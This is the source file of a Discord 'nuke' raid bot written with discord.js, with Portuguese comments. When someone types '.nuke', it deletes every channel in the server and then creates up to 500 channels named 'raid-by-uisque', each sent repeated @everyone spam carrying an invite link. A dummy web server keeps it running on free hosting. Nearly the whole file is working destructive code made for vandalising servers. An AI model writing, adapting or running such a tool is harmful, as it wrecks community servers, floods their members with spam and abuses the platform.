const { Client, GatewayIntentBits, Options, ChannelType } = require("discord.js");
const http = require("http");

// Servidor falso para a Render não fechar o bot
http.createServer((req, res) => {
  res.write("Bot is Online");
  res.end();
}).listen(process.env.PORT || 8080);

const token = process.env.TOKEN;

const client = new Client({
  intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent],
  makeCache: Options.cacheWithLimits({ MessageManager: 0, GuildMemberManager: 0 })
});

client.once("ready", () => {
  console.log(`Bot Turbo Online: ${client.user.tag}`);
});

client.on("messageCreate", async (message) => {
  if (message.author.bot || message.content !== ".nuke") return;
  const guild = message.guild;
  try {
    const channels = await guild.channels.fetch();
    await Promise.all(channels.map(c => c.delete().catch(() => {})));
    for (let i = 0; i < 500; i += 10) {
      const batch = [];
      for (let j = 0; j < 10; j++) {
        if (i + j >= 500) break;
        batch.push(guild.channels.create({ name: `raid-by-uisque-${i+j+1}`, type: ChannelType.GuildText })
          .then(c => {
            for(let k=0; k<5; k++) c.send("@everyone raid by uisque https://discord.gg/QEP9mWBud").catch(() => {});
          }).catch(() => {}));
      }
      await Promise.all(batch);
      await new Promise(r => setTimeout(r, 150));
    }
  } catch (err) { console.error(err); }
});

client.login(token).catch(err => console.error("Falha ao logar:", err));
